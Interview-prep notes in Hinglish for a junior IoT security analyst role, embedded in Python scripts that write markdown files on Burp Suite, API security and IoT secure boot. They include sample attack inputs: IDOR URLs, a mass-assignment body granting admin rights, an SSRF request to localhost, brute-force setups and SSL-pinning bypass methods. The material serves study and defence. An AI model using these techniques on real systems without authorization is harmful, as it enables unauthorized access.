> *"Burp Suite essentially ek controlled MITM attack hai — HTTPS decrypt karne ke liye apna CA certificate browser mein install karte hain."*

> *"Secure Boot manufacturer ki private key se signed firmware verify karta hai — tampered firmware ki signature match nahi karti, device boot nahi hota."*

> *"SQL Injection mein user data interpreter ke paas command ban jaata hai — fix: parameterized queries mein data aur query alag-alag treat hote hain."*

> *"Nmap -sS half-open scan hai — connection complete nahi karta isliye logs mein appear hone ke chances kam hote hain."*

> *"Pen tester aur attacker mein ek hi fark hota hai — written authorization."*

---
*File 9 of 9 — Quick Reference Cheat Sheet ✅*
*All files ready for: 01-BurpSuite, 02-API, 03-IoT, 04-Injections, 05-Nmap, 06-Networking+Wireshark, 07-Threading+CyberLaws+NetworkSecurity, 08-Resume+Crypto, 09-CheatSheet*

---

## 10. Kimi/1.md

Source: Kimi/1.md


# Creating a comprehensive interview preparation README file based on the job description
# and the user's resume, covering all the topics mentioned in Hinglish

content = """# 🎯 Complete Interview Preparation Guide - Junior IoT Security Analyst
## AKS IT Services - Second Round Interview

---

## 📋 Table of Contents
1. [Burp Suite - Complete Guide](#1-burp-suite-complete-guide)
2. [API Security & Testing](#2-api-security--testing)
3. [IoT & Embedded Systems](#3-iot--embedded-systems)
4. [Injection Attacks](#4-injection-attacks)
5. [Nmap - Network Mapper](#5-nmap-network-mapper)
6. [Networking Fundamentals](#6-networking-fundamentals)
7. [Threading & Multithreading](#7-threading--multithreading)
8. [Cyber Laws](#8-cyber-laws)
9. [Security Devices & Concepts](#9-security-devices--concepts)
10. [Wireshark Deep Dive](#10-wireshark-deep-dive)
11. [Resume-Based Questions](#11-resume-based-questions)

---

# 1. BURP SUITE - COMPLETE GUIDE

## 🔷 Burp Suite Kya Hai?

**Burp Suite** ek professional web application security testing tool hai jo PortSwigger company ne banaya hai. Ye ek **HTTP/HTTPS Proxy Tool** hai jo web traffic ko intercept, analyze, aur modify karne ke liye use hota hai.

### Real Life Example:
Socho tum ek restaurant me ho aur waiter tumhare aur kitchen ke beech me hai. Tum order dete ho, waiter usse kitchen me le jaata hai, aur khana banke wapas aata hai. **Burp Suite bhi exactly waise hi kaam karta hai** - ye tumhare browser (client) aur web server ke beech me "mediator" ki tarah kaam karta hai.

---

## 🔷 Kyu Use Kiya Jaata Hai?

1. **Web Application Security Testing**: Websites me vulnerabilities dhoondhne ke liye
2. **Request/Response Analysis**: HTTP requests ko dekhne aur samajhne ke liye
3. **Manual Penetration Testing**: Hands-on security testing ke liye
4. **Automation**: Automated attacks run karne ke liye
5. **Bug Bounty Hunting**: Real-world vulnerabilities find karne ke liye

---

## 🔷 Main Purpose Kya Hai?

Burp Suite ka main purpose hai **web applications me security flaws identify karna** jaise:
- SQL Injection
- Cross-Site Scripting (XSS)
- Authentication Bypass
- Business Logic Flaws
- Information Disclosure

---

## 🔷 Kya Ye Mediator Ki Tarah Work Karta Hai?

**Haan, bilkul!** Burp Suite ek **Proxy Server** ki tarah kaam karta hai:

```
[Your Browser] <---> [Burp Suite Proxy] <---> [Web Server]
     |                      |                      |
   Request              Intercepted            Forwarded
   Sent                 & Analyzed              to Server
```

### Working Process:
1. Browser me proxy settings configure karo (127.0.0.1:8080)
2. Jab tum koi website open karte ho, request pehle Burp me jaati hai
3. Burp me tum request ko rok sakte ho (Intercept ON)
4. Request ko modify karke forward kar sakte ho
5. Server se aane wala response bhi Burp se guzarta hai

---

## 🔷 SSL Encrypted Hone Par Kaise Requests Dekhta Hai?

### CA Certificate Installation:

**Step-by-Step Process:**

1. **Burp CA Certificate Export**:
   - Burp Suite open karo
   - Proxy > Options > Import/Export CA Certificate
   - "Export" > "Certificate in DER format" select karo
   - Save karo (e.g., cacert.der)

2. **Certificate Import in Browser**:
   - Chrome: Settings > Privacy and Security > Security > Manage Certificates
   - "Authorities" tab > Import > cacert.der select karo
   - "Trust this CA to identify websites" tick karo

3. **Working Mechanism**:
   - Jab SSL encrypted traffic aata hai, Burp apna certificate use karke **Man-in-the-Middle (MITM)** ban jaata hai
   - Client ko lagta hai ki wo directly server se baat kar raha hai
   - Actually wo Burp se baat kar raha hai, aur Burp server se
   - Burp decrypt karta hai, analyze karta hai, fir re-encrypt karke bhejta hai

### Technical Explanation:
```
Normal SSL:     Client <--[Encrypted]--> Server
With Burp:      Client <--[Burp Cert]--> Burp <--[Server Cert]--> Server
```

---

## 🔷 INTRUDER - Complete Guide

### Intruder Kya Hai?

**Intruder** Burp Suite ka ek automated attack tool hai jo customized attacks run karne ke liye use hota hai. Ye brute-force attacks, fuzzing, aur automated testing ke liye perfect hai.

### Real Life Example:
Socho tumhe ek locker ka combination lock todna hai (ethical hacking context me). Tumhare paas 4 digits hai (0000 se 9999 tak). Tum manually har ek try karoge to bahut time lagega. **Intruder ek automated machine hai jo har possible combination automatically try karti hai**.

---

## 🔷 Intruder Kyu Use Hota Hai?

1. **Automated Testing**: Manual testing me time bachata hai
2. **Brute Force Attacks**: Password guessing ke liye
3. **Fuzzing**: Unexpected inputs se vulnerabilities dhoondhne ke liye
4. **Parameter Manipulation**: Different values ke saath testing ke liye
5. **Enumeration**: Hidden resources dhoondhne ke liye

---

## 🔷 Intruder Kaise Use Hota Hai?

### Step-by-Step Process:

**Step 1: Target Set Karna**
- Koi request Proxy > HTTP History se right-click karo
- "Send to Intruder" select karo

**Step 2: Positions Configure Karna**
- Intruder > Positions tab me jao
- "Clear §" button se default positions hatao
- Jahan attack karna hai, wahan cursor rakho
- "Add §" button se position mark karo
- Attack type select karo (see below)

**Step 3: Payloads Set Karna**
- Intruder > Payloads tab me jao
- Payload set select karo
- Payload type choose karo
- Payload list add karo

**Step 4: Attack Start Karna**
- "Start Attack" button click karo
- Results analyze karo

---

## 🔷 Intruder Attack Types (Kitne Type Ke Hote Hai)

### 1. **Sniper Attack** (Single Payload, Single Position)
- **Kya Hai**: Ek position pe ek payload list
- **Use Case**: Username ya password field test karna
- **Example**: Ek login form me sirf username enumerate karna

### 2. **Battering Ram** (Single Payload, Multiple Positions)
- **Kya Hai**: Same payload multiple positions pe simultaneously
- **Use Case**: Jahan same value multiple jagah chahiye
- **Example**: Username aur password dono me same value dalna

### 3. **Pitchfork** (Multiple Payloads, Multiple Positions)
- **Kya Hai**: Har position ke liye alag payload list, parallel execution
- **Use Case**: Username-password pair testing
- **Example**: 
  - Position 1: admin, user, test
  - Position 2: admin123, user123, test123
  - Combinations: (admin,admin123), (user,user123), (test,test123)

### 4. **Cluster Bomb** (Multiple Payloads, All Combinations)
- **Kya Hai**: Har possible combination try karta hai
- **Use Case**: Brute force attacks
- **Example**:
  - Position 1: admin, user (2 values)
  - Position 2: pass123, 123456 (2 values)
  - Total combinations: 2 × 2 = 4
  - (admin,pass123), (admin,123456), (user,pass123), (user,123456)

---

## 🔷 Payload Types in Intruder

### 1. **Simple List**
- **Kya Hai**: Pre-defined ya custom list of strings
- **Use**: Common passwords, usernames, directory names
- **Example**: ["admin", "root", "user", "test"]

### 2. **Runtime File**
- **Kya Hai**: External file se payload load karna
- **Use**: Large wordlists (rockyou.txt, etc.)
- **Example**: /usr/share/wordlists/rockyou.txt

### 3. **Numbers**
- **Kya Hai**: Sequential numbers
- **Use**: ID enumeration, OTP brute force
- **Example**: 0000 se 9999 tak (4-digit PIN)

### 4. **Dates**
- **Kya Hai**: Date ranges
- **Use**: Date-based parameters test karna
- **Example**: 01/01/2020 se 31/12/2023 tak

### 5. **Brute Forcer**
- **Kya Hai**: Character combinations
- **Use**: Character-based brute force
- **Example**: a-z, A-Z, 0-9 se 8-character passwords

### 6. **Character Substitution**
- **Kya Hai**: Characters ko replace karna
- **Use**: Common substitutions (a->@, s->$)
- **Example**: "password" -> "p@$$w0rd"

### 7. **Case Modification**
- **Kya Hai**: Uppercase/lowercase variations
- **Use**: Case-insensitive testing
- **Example**: "Admin", "ADMIN", "admin"

### 8. **Recursive Grep**
- **Kya Hai**: Response se value extract karke next request me use karna
- **Use**: CSRF tokens, session IDs handle karna
- **Example**: Login page ka CSRF token automatically extract karna

---

## 🔷 Burp Suite Ke Other Important Components

### 1. **Proxy**
- **Kya Hai**: Traffic intercept aur modify karne ka main tool
- **Use**: Manual testing, request modification
- **Settings**: Intercept on/off, match and replace rules

### 2. **Repeater**
- **Kya Hai**: Single request ko baar-baar modify aur send karna
- **Use**: Manual testing, single request tweaking
- **Example**: Same login request me alag-alag passwords try karna

### 3. **Scanner** (Professional Version)
- **Kya Hai**: Automated vulnerability scanner
- **Use**: Common vulnerabilities automatically detect karna
- **Types**: Crawl, Audit, Crawl and Audit

### 4. **Sequencer**
- **Kya Hai**: Session tokens/randomness analyze karna
- **Use**: Predictable session IDs detect karna
- **Example**: Cookie values ka randomness check karna

### 5. **Decoder**
- **Kya Hai**: Encoding/decoding operations
- **Use**: URL, Base64, HTML encoding/decoding
- **Example**: JWT tokens decode karna

### 6. **Comparer**
- **Kya Hai**: Do responses compare karna
- **Use**: Different inputs ka effect compare karna
- **Example**: Valid vs Invalid login response compare karna

### 7. **Extender**
- **Kya Hai**: BApp Store se extensions install karna
- **Use**: Additional functionality add karna
- **Popular Extensions**: Logger++, Autorize, Turbo Intruder

---

## 🔷 Burp Suite Interview Questions & Answers

### Q1: Burp Suite me Proxy aur Repeater me kya difference hai?
**Answer**: 
- **Proxy**: Real-time traffic intercept karta hai. Jab tum browser se kuch request karte ho, wo pehle Proxy me aati hai. Ye mediator ki tarah kaam karta hai.
- **Repeater**: Manual testing ke liye hai. Tum koi request copy karke Repeater me paste karte ho aur baar-baar modify karke send karte ho. Ye automated nahi hai, manual testing ke liye hai.

### Q2: Burp Suite free version aur Professional version me kya difference hai?
**Answer**:
- **Free Version**: Limited features - Proxy, Repeater, Intruder (limited speed), Decoder, Comparer, Sequencer
- **Professional**: Scanner (automated vulnerability detection), faster Intruder, project files, reporting, extensions support

### Q3: Burp Suite me SSL pinning bypass kaise karte hai?
**Answer**:
- Mobile apps me SSL pinning hoti hai jo Burp certificate ko reject kar deti hai
- Bypass methods:
  1. **Frida scripts**: SSL pinning disable karne ke liye
  2. **Objection**: Runtime mobile exploration
  3. **Xposed Framework**: SSL pinning bypass modules
  4. **APK patching**: Smali code modify karke

### Q4: Intruder me Sniper aur Cluster Bomb attack me kya difference hai?
**Answer**:
- **Sniper**: Ek position, ek payload list. Har payload ek position pe try hota hai.
- **Cluster Bomb**: Multiple positions, multiple payload lists. Har possible combination try hota hai (Cartesian product).

### Q5: Burp Suite me match and replace kaise kaam karta hai?
**Answer**:
- Proxy > Options > Match and Replace rules
- Automatically request/response me specific patterns replace karta hai
- Example: User-Agent header automatically modify karna, specific cookies add karna

---

"""

# Save to file
with open('/mnt/kimi/output/Interview_Preparation_Part1.md', 'w', encoding='utf-8') as f:
    f.write(content)

print("Part 1 created successfully!")

---

## 11. Kimi/2.md

Source: Kimi/2.md


content2 = """# 2. API SECURITY & TESTING

## 🔷 API Kya Hai?

**API (Application Programming Interface)** do software applications ke beech communication ka ek medium hai. Ye ek contract hai jo batata hai ki ek application doosre se kaise baat karegi.

### Real Life Example:
Socho tum ek restaurant me ho. Tum menu dekh ke waiter ko order dete ho. Waiter kitchen me jaake chef ko order batata hai. Chef khana banata hai aur waiter tumhe serve karta hai.

**Yahan:**
- **Tum** = Client Application
- **Waiter** = API
- **Kitchen/Chef** = Server Application
- **Menu** = API Documentation

API exactly waise hi kaam karta hai - client aur server ke beech mediator hai.

---

## 🔷 API Kaise Kaam Karta Hai?

### Basic Architecture:
```
[Client App] --(HTTP Request)--> [API Server] --(Process)--> [Database]
     ^                                                      |
     |-----------------(HTTP Response)----------------------|
```

### API Request Components:

1. **Endpoint**: API ka address (URL)
   - Example: `https://api.example.com/users`

2. **Method**: Action type (HTTP Verb)
   - GET: Data retrieve karna
   - POST: Data create karna
   - PUT: Data update karna (complete)
   - PATCH: Data update karna (partial)
   - DELETE: Data delete karna

3. **Headers**: Metadata
   - Content-Type: application/json
   - Authorization: Bearer token
   - User-Agent: Client info

4. **Body**: Actual data (POST/PUT me)
   ```json
   {
     "username": "admin",
     "password": "secret123"
   }
   ```

---

## 🔷 API Testing Kya Hoti Hai?

API testing me hum API endpoints ko test karte hai security, functionality, reliability, aur performance check karne ke liye.

### Types of API Testing:

1. **Functional Testing**: API sahi data return kar raha hai ya nahi
2. **Security Testing**: Authentication, authorization, input validation
3. **Load Testing**: Kitne concurrent users handle kar sakta hai
4. **Error Handling**: Invalid inputs pe kya response aata hai

---

## 🔷 Postman - Complete Guide

### Postman Kya Hai?

**Postman** ek API development aur testing tool hai jo API requests manually send karne ke liye use hota hai.

### Real Life Example:
Burp Suite jaise hi hai, lekin Postman more user-friendly hai aur mainly API testing ke liye designed hai. Burp security testing pe focus karta hai, Postman API development pe.

### Postman Kaise Use Karte Hai:

**Step 1: Request Create Karna**
- New > Request
- Method select karo (GET, POST, etc.)
- URL enter karo

**Step 2: Headers Add Karna**
- Headers tab me jao
- Key-Value pairs add karo
- Example: Authorization: Bearer eyJhbGciOiJIUzI1NiIs...

**Step 3: Body Add Karna** (POST/PUT ke liye)
- Body tab me jao
- Format select karo (raw, form-data, x-www-form-urlencoded)
- JSON data enter karo

**Step 4: Send Karna**
- "Send" button click karo
- Response dekho (Status code, Body, Headers, Time)

### Postman Features:

1. **Collections**: APIs organize karne ke liye folders
2. **Environment Variables**: Different environments (dev, staging, prod)
3. **Tests**: Automated assertions (JavaScript)
4. **Pre-request Scripts**: Request send karne se pehle code run karna
5. **Runner**: Collection automate karna
6. **Monitor**: APIs regularly test karna

---

## 🔷 OWASP API Security Top 10

### 1. **API1:2023 - Broken Object Level Authorization (BOLA)**
**Kya Hai**: User kisi doosre user ka data access kar pa raha hai

**Example**:
```
GET /api/users/123/orders  <- Tumhara account
GET /api/users/124/orders  <- Doosre ka account (BOLA!)
```

**Prevention**:
- Har request me authorization check karo
- Indirect object references use karo
- Access control lists implement karo

---

### 2. **API2:2023 - Broken Authentication**
**Kya Hai**: Weak authentication mechanisms

**Vulnerabilities**:
- Weak passwords allowed
- No rate limiting on login
- JWT tokens without expiration
- Predictable session IDs

**Prevention**:
- Strong password policy
- Multi-factor authentication
- JWT short expiration
- Rate limiting implement karo

---

### 3. **API3:2023 - Broken Object Property Level Authorization**
**Kya Hai**: User sensitive data access kar pa raha hai jo nahi karna chahiye

**Example**:
```json
// Request: GET /api/users/123
// Response me password bhi aa raha hai!
{
  "id": 123,
  "username": "john",
  "password": "secret123",  // <- Ye nahi aana chahiye!
  "email": "john@example.com"
}
```

**Prevention**:
- Data filtering implement karo
- Sensitive fields exclude karo
- Response schema validation

---

### 4. **API4:2023 - Unrestricted Resource Consumption**
**Kya Hai**: API ko abuse karke server resources exhaust karna

**Attacks**:
- No rate limiting
- Large payload uploads
- Complex queries
- Pagination bypass

**Prevention**:
- Rate limiting (requests per minute)
- Payload size limits
- Query timeout limits
- Pagination enforce karo

---

### 5. **API5:2023 - Broken Function Level Authorization**
**Kya Hai**: Normal user admin functions access kar pa raha hai

**Example**:
- User role: "customer"
- But DELETE /api/admin/users/123 work kar raha hai!

**Prevention**:
- Role-based access control (RBAC)
- Deny by default policy
- Regular access control testing

---

### 6. **API6:2023 - Unrestricted Access to Sensitive Business Flows**
**Kya Hai**: Automated attacks on business logic

**Examples**:
- Automated ticket booking (scalping)
- Bulk product purchases
- Automated account creation

**Prevention**:
- CAPTCHA implement karo
- Device fingerprinting
- Behavioral analysis
- Step-up authentication

---

### 7. **API7:2023 - Server Side Request Forgery (SSRF)**
**Kya Hai**: API ko internal resources access karne pe majboor karna

**Example**:
```
POST /api/fetch-image
{
  "url": "http://localhost:8080/admin"  // Internal admin panel!
}
```

**Prevention**:
- URL whitelist karo
- Internal IP block karo
- DNS resolution validate karo

---

### 8. **API8:2023 - Security Misconfiguration**
**Kya Hai**: Default configurations, unnecessary features enabled

**Examples**:
- Default credentials
- Verbose error messages
- Unnecessary HTTP methods enabled
- Security headers missing

**Prevention**:
- Security hardening
- Regular configuration audits
- Automated security scanning

---

### 9. **API9:2023 - Improper Inventory Management**
**Kya Hai**: Old API versions, shadow APIs

**Examples**:
- Deprecated APIs still running
- /api/v1/ still accessible when /api/v2/ is latest
- Undocumented internal APIs

**Prevention**:
- API inventory maintain karo
- Versioning strategy
- Regular API audits
- Documentation update karo

---

### 10. **API10:2023 - Unsafe Consumption of APIs**
**Kya Hai**: Third-party APIs se unsafe data handling

**Examples**:
- No validation on third-party data
- Blind trust on external APIs
- SSRF through third-party callbacks

**Prevention**:
- Input validation
- Output encoding
- Error handling
- Timeout settings

---

## 🔷 Common API Vulnerabilities

### 1. **IDOR (Insecure Direct Object Reference)**
**Kya Hai**: Direct reference se unauthorized data access

**Example**:
```
GET /api/invoices?id=1001  <- Tumhari invoice
GET /api/invoices?id=1002  <- Doosre ki invoice (IDOR!)
```

---

### 2. **Mass Assignment**
**Kya Hai**: Extra fields bhi update ho jaati hai jo nahi honi chahiye

**Example**:
```json
// Normal request:
POST /api/users/update
{
  "name": "John",
  "email": "john@example.com"
}

// Attacker adds:
{
  "name": "John",
  "email": "john@example.com",
  "is_admin": true,  // <- Ye bhi update ho gaya!
  "password": "hacked123"
}
```

**Prevention**:
- Whitelist approach (allowed fields define karo)
- DTOs (Data Transfer Objects) use karo
- Input validation

---

### 3. **JWT Security Issues**
**Kya Hai**: JSON Web Tokens me vulnerabilities

**Common Issues**:
- **None Algorithm**: alg: "none" se signature bypass
- **Weak Secret**: Brute forceable JWT secret
- **No Expiration**: Lifetime tokens
- **Sensitive Data**: JWT payload me passwords

**Prevention**:
- Strong signing algorithms (RS256, ES256)
- Short expiration time
- Secure key storage
- Payload me sensitive data mat rakho

---

### 4. **API Key Leakage**
**Kya Hai**: API keys public me expose ho jaati hai

**Sources**:
- GitHub repositories
- Client-side JavaScript
- Mobile app decompilation
- Logs

**Prevention**:
- API key rotation
- Scope limitation
- Monitoring
- Never client-side hardcode karo

---

## 🔷 API Testing Tools

1. **Postman**: Manual API testing
2. **Burp Suite**: API security testing
3. **OWASP ZAP**: Open source alternative
4. **Insomnia**: Postman alternative
5. **REST Assured**: Java-based automation
6. **cURL**: Command line testing

---

## 🔷 API Testing Interview Questions & Answers

### Q1: REST API aur SOAP API me kya difference hai?
**Answer**:
- **REST**: Representational State Transfer, HTTP methods use karta hai (GET, POST, PUT, DELETE), JSON/XML format, lightweight, stateless
- **SOAP**: Simple Object Access Protocol, XML based, strict standards, WS-* protocols support, heavy, built-in security

### Q2: HTTP status codes ke baare me batao
**Answer**:
- **1xx**: Informational (100 Continue)
- **2xx**: Success (200 OK, 201 Created, 204 No Content)
- **3xx**: Redirection (301 Moved Permanently, 302 Found)
- **4xx**: Client Error (400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found, 429 Too Many Requests)
- **5xx**: Server Error (500 Internal Server Error, 502 Bad Gateway, 503 Service Unavailable)

### Q3: OAuth 2.0 ka flow explain karo
**Answer**:
1. User application ko authorize karta hai
2. Application authorization server se access token request karta hai
3. Authorization server user se authenticate karke token deta hai
4. Application resource server pe token ke saath request karta hai
5. Resource server token validate karke data deta hai

### Q4: Rate limiting kya hai aur kaise implement karte hai?
**Answer**:
Rate limiting ek client specific time me kitne requests kar sakta hai, ye limit karna hai.

**Methods**:
- Fixed Window: Fixed time window me count
- Sliding Window: Rolling time window
- Token Bucket: Tokens consume karke requests allow
- Leaky Bucket: Queue-based processing

### Q5: GraphQL me kya security issues hoti hai?
**Answer**:
- **Query Depth**: Deep nested queries se DoS
- **Complexity**: Expensive queries
- **Introspection**: Schema disclosure
- **Batching**: Multiple operations ek request me
- **Authorization**: Field-level access control

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part2.md', 'w', encoding='utf-8') as f:
    f.write(content2)

print("Part 2 created successfully!")

---

## 12. Kimi/3.md

Source: Kimi/3.md


content3 = """# 3. IOT & EMBEDDED SYSTEMS

## 🔷 IoT (Internet of Things) Kya Hai?

**IoT** wo devices hai jo internet se connected hain aur data exchange kar sakti hai bina human intervention ke. Ye physical objects ko digital world se jodti hai.

### Real Life Example:
Socho tumhare ghar me ek smart bulb hai. Tum phone se usse on/off kar sakte ho, brightness adjust kar sakte ho, aur wo automatically sunset ke time on ho jaati hai. Ye bulb internet se connected hai, aur cloud se "sunset time" data le rahi hai. **Ye hai IoT!**

---

## 🔷 IoT Kyu Hoti Hai?

1. **Automation**: Kaam automatically ho jaata hai
2. **Remote Control**: Door se control kar sakte ho
3. **Data Collection**: Real-time data milta hai
4. **Efficiency**: Resources save hote hain
5. **Monitoring**: 24/7 monitoring possible hai

---

## 🔷 IoT Kaise Kaam Karti Hai?

### IoT Architecture (4 Layers):

```
┌─────────────────────────────────────┐
│     Layer 4: Application Layer      │  <- User apps, dashboards
│    (Mobile Apps, Web Dashboards)    │
├─────────────────────────────────────┤
│     Layer 3: Processing Layer       │  <- Cloud, data analytics
│   (Cloud Platforms, AI/ML Models)   │
├─────────────────────────────────────┤
│     Layer 2: Network Layer          │  <- Connectivity
│   (WiFi, Bluetooth, Zigbee, LoRa)   │
├─────────────────────────────────────┤
│     Layer 1: Perception Layer       │  <- Sensors & Actuators
│   (Sensors, Microcontrollers)       │
└─────────────────────────────────────┘
```

### Working Process:
1. **Sensors** data collect karte hain (temperature, motion, etc.)
2. **Microcontroller** data process karta hai
3. **Connectivity Module** data cloud pe bhejta hai
4. **Cloud** data store aur analyze karta hai
5. **Application** user ko data dikhata hai
6. **Commands** wapas device pe jaate hain

---

## 🔷 IoT Devices Ke Examples

### Consumer IoT:
1. **Smart Home**: Alexa, Google Home, Smart Bulbs, Smart Locks
2. **Wearables**: Smart Watches, Fitness Bands
3. **Smart Appliances**: Refrigerator, AC, Washing Machine

### Industrial IoT (IIoT):
1. **Manufacturing**: Assembly line sensors, Predictive maintenance
2. **Healthcare**: Patient monitors, Smart pills
3. **Agriculture**: Soil sensors, Automated irrigation
4. **Smart Cities**: Traffic lights, Air quality monitors

---

## 🔷 IoT Device Specifications (Resources)

### 1. **Raspberry Pi 4**
- **RAM**: 2GB / 4GB / 8GB LPDDR4
- **Storage**: MicroSD card (upto 1TB)
- **Processor**: Broadcom BCM2711, Quad core Cortex-A72 @ 1.5GHz
- **Connectivity**: WiFi, Bluetooth 5.0, Gigabit Ethernet
- **GPIO**: 40-pin GPIO header
- **Power**: 5V DC via USB-C (3A)
- **OS**: Raspberry Pi OS, Linux, Windows IoT

### 2. **Arduino Uno**
- **RAM**: 2KB SRAM
- **Storage**: 32KB Flash (0.5KB bootloader), 1KB EEPROM
- **Processor**: ATmega328P, 16MHz
- **Connectivity**: USB, Serial (external shields for WiFi/BT)
- **GPIO**: 14 digital pins, 6 analog pins
- **Power**: 5V (USB) / 7-12V (external)
- **OS**: No OS (bare metal programming)

### 3. **ESP32**
- **RAM**: 520KB SRAM
- **Storage**: 4MB Flash (typical)
- **Processor**: Dual-core Xtensa LX6 @ 240MHz
- **Connectivity**: WiFi 802.11 b/g/n, Bluetooth 4.2/BLE
- **GPIO**: 34 programmable GPIOs
- **Power**: 3.3V, Low power modes
- **OS**: FreeRTOS, Arduino, MicroPython

### 4. **STM32 (Blue Pill)**
- **RAM**: 20KB SRAM
- **Storage**: 64KB Flash
- **Processor**: ARM Cortex-M3 @ 72MHz
- **Connectivity**: USB, CAN, UART, SPI, I2C
- **GPIO**: 37 GPIOs
- **Power**: 3.3V
- **OS**: FreeRTOS, bare metal

---

## 🔷 Flash ROM vs RAM - Detailed Explanation

### Flash ROM (Read-Only Memory)

**Kya Hai**: Non-volatile memory jisme firmware/program store hota hai. Power jaane ke baad bhi data rehta hai.

**Characteristics**:
- **Non-volatile**: Power off hone pe data save rehta hai
- **Slow**: RAM se slow hota hai
- **Limited Write Cycles**: 10,000 - 100,000 write cycles
- **Use**: Firmware, bootloader, configuration storage

**Real Life Example**:
Socho Flash ROM ek diary hai jisme tum important cheezein likhte ho. Ye permanent record hai. Agar light chali jaaye to bhi diary me likha rehta hai.

### RAM (Random Access Memory)

**Kya Hai**: Volatile memory jo runtime me data aur variables store karti hai. Fast access ke liye use hoti hai.

**Characteristics**:
- **Volatile**: Power off = Data lost
- **Fast**: Flash se bahut fast
- **Unlimited Writes**: Unlimited read/write cycles
- **Use**: Variables, stack, heap, runtime data

**Real Life Example**:
RAM tumhari working memory hai - jaise tum koi calculation mentally karte ho. Agar distraction ho jaaye (power off), calculation bhool jaate ho.

### Comparison:

| Feature | Flash ROM | RAM |
|---------|-----------|-----|
| Volatility | Non-volatile | Volatile |
| Speed | Slow (microseconds) | Fast (nanoseconds) |
| Write Cycles | Limited | Unlimited |
| Use Case | Firmware, Storage | Runtime variables |
| Cost | Cheaper per GB | Expensive |
| Size | Larger | Smaller |

---

## 🔷 Secure Boot Kya Hai?

### Definition:
**Secure Boot** ek security feature hai jo ensure karta hai ki device sirf trusted/verified software hi boot kare. Malicious ya tampered code ko execute hone se rokta hai.

### Real Life Example:
Socho ek VIP event hai jisme entry sirf verified guests ko hi hai. Gate pe security guard har guest ka ID check karta hai guest list se. Agar match nahi hota, entry nahi milti. **Secure Boot bhi waise hi kaam karta hai** - har code module verify hota hai trusted key se pehle execute hone se.

---

## 🔷 Secure Boot Kyu Hoti Hai?

1. **Malware Protection**: Boot-level malware (bootkits) se bachao
2. **Firmware Integrity**: Tampered firmware detect karna
3. **Supply Chain Security**: Unauthorized firmware flashing rokna
4. **Compliance**: Security standards meet karna
5. **Root of Trust**: Trusted execution environment establish karna

---

## 🔷 Secure Boot Kaise Kaam Karti Hai?

### Boot Process with Secure Boot:

```
Step 1: ROM Bootloader (Primary Bootloader)
        ↓ [Immutable, burned in hardware]
Step 2: Secondary Bootloader Check
        ↓ [Verify Signature using Public Key]
Step 3: Kernel Verification
        ↓ [Verify Kernel Signature]
Step 4: Init/System Verification
        ↓ [Verify System Files]
Step 5: OS Boot
```

### Chain of Trust:
```
[Hardware Root of Trust]
         ↓
[ROM Code - Immutable]
         ↓ Verify
[Bootloader - Signed]
         ↓ Verify
[Kernel - Signed]
         ↓ Verify
[OS/Applications]
```

---

## 🔷 Secure Boot Me Signature Verify Hota Hai Ya Nahi?

**HAAN, bilkul hota hai!** Yehi Secure Boot ka main concept hai.

### Signature Verification Process:

1. **Digital Signature**: Har firmware component pe digital signature hoti hai
2. **Public Key**: Device me public key store hoti hai (ROM/OTP/eFuse)
3. **Verification**: Bootloader hash calculate karke signature verify karta hai
4. **Decision**: 
   - Valid → Boot continue
   - Invalid → Boot stop/Recovery mode

### Technical Flow:
```
Firmware Image + Signature
         ↓
    [Hash Calculate]
         ↓
    [Decrypt Signature with Public Key]
         ↓
    [Compare Hashes]
         ↓
    Match? → YES → Boot Continue
    Match? → NO  → Boot Halt
```

### Kyu Kiya Jaata Hai?

**Security Reasons**:
1. **Authentication**: Firmware authorized entity ne sign kiya hai
2. **Integrity**: Firmware modify nahi hua hai
3. **Non-repudiation**: Signer deny nahi kar sakta

**Agar Verify Nahi Kiya Jaaye To**:
- Attacker malicious firmware flash kar sakta hai
- Bootkits install ho sakte hain
- Device compromise ho sakta hai
- Root of trust break ho jaata hai

---

## 🔷 Fast Boot Kya Hai?

### Definition:
**Fast Boot** ek optimization technique hai jo device ko jaldi boot karne ke liye use hoti hai. Ye mainly development aur testing ke liye use hota hai.

### Fast Boot Kyu Hoti Hai?

1. **Development Speed**: Developers ko baar-baar reboot karna padta hai
2. **Testing**: Quick iteration ke liye
3. **Recovery**: Device recover karna easy ho jaata hai
4. **Flashing**: Firmware flash karna fast ho jaata hai

---

## 🔷 Fast Boot Kaise Kaam Karta Hai?

### Android Fastboot Mode:

**Kya Hai**: Ek protocol hai jo device ko bootloader mode me commands accept karne deta hai.

**Capabilities**:
- Partition flash karna (system, boot, recovery)
- Boot image load karna bina flash kiye
- Device unlock/lock karna
- Data erase karna

### Fast Boot Commands:
```bash
# Device connect check
fastboot devices

# Boot image flash
fastboot flash boot boot.img

# System partition flash
fastboot flash system system.img

# Recovery flash
fastboot flash recovery recovery.img

# Boot without flashing
fastboot boot custom_boot.img

# OEM unlock
fastboot oem unlock
```

### Secure Boot vs Fast Boot:

| Feature | Secure Boot | Fast Boot |
|---------|-------------|-----------|
| Purpose | Security | Convenience |
| Verification | Yes | No/Optional |
| Use Case | Production | Development |
| Speed | Slower (verification) | Faster |
| Risk | Low | Higher |

---

## 🔷 Embedded Systems Basics

### Embedded System Kya Hai?

**Embedded System** ek dedicated computer system hai jo specific task ke liye designed hai. Ye larger mechanical ya electronic system ka part hota hai.

### Characteristics:
1. **Dedicated Function**: Specific task ke liye
2. **Real-time**: Time constraints hote hain
3. **Resource Constrained**: Limited RAM/Storage
4. **Low Power**: Battery efficient
5. **Reliable**: Long-term operation

---

## 🔷 Microcontroller (MCU) Kya Hai?

### Definition:
**Microcontroller** ek compact integrated circuit hai jo processor core, memory, aur I/O peripherals ek chip pe combine karta hai.

### Components:
1. **CPU Core**: Processing unit
2. **Memory**: RAM, Flash/ROM
3. **Timers/Counters**: Time-based operations
4. **I/O Ports**: External devices connect karne ke liye
5. **ADC/DAC**: Analog-Digital conversion
6. **Communication**: UART, SPI, I2C, USB

### Popular Microcontrollers:
- **Arduino**: ATmega328P, ATmega2560
- **ESP**: ESP8266, ESP32
- **STM**: STM32 series (ARM Cortex)
- **PIC**: Microchip PIC series
- **Raspberry Pi Pico**: RP2040

---

## 🔷 Firmware Kya Hai?

### Definition:
**Firmware** embedded system me chalne wala software hai jo hardware ko control karta hai. Ye Flash ROM me store hota hai.

### Firmware Components:
1. **Bootloader**: Initial boot code
2. **Kernel/OS**: RTOS ya bare metal
3. **Drivers**: Hardware interface
4. **Application Logic**: Main functionality
5. **Configuration**: Settings aur parameters

---

## 🔷 IoT Security Challenges

### 1. **Physical Security**
